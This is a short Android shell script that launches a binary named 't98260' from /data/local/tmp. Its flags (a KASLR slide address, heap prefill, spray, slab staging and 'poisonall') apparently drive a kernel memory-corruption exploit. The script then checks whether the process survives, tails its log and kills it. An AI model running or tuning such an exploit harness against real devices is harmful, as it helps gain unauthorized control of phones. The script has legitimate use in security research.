#!/system/bin/sh
cd /data/local/tmp
./t98260 --slide 0x2738880000 --target bootid --prefill 14000 \
    --pushers 90 --msf-pre 200 --msf-slabs 10 --msf-stages 4 --msf-stage-ms 20 \
    --spray 400 --poisonall --rounds 1 > /data/local/tmp/h.log 2>&1 &
TPID=$!
sleep 8
echo "--- ps (alive?)"
ps -A -o PID,STAT,PCY,NAME 2>/dev/null | grep -E "t98260|PID" | head -6
echo "--- log"
tail -3 /data/local/tmp/h.log
sleep 4
echo "--- ps again"
ps -A -o PID,STAT,PCY,NAME 2>/dev/null | grep t98260 | head -6
kill -9 $TPID 2>/dev/null
echo done
